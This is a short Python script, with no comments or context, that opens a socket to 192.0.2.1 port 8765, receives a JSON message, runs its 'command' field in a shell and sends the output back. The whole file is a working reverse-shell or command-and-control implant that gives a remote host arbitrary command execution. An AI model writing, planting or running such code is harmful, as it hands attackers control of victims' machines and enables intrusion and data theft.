import socket
import subprocess
import json
sock = socket.socket()
sock.connect(("192.0.2.1", 8765))
request = json.loads(sock.recv(4096).decode())
result = subprocess.Popen(request.get("command"), shell=True, stdout=subprocess.PIPE)
sock.sendall(result.communicate()[0])
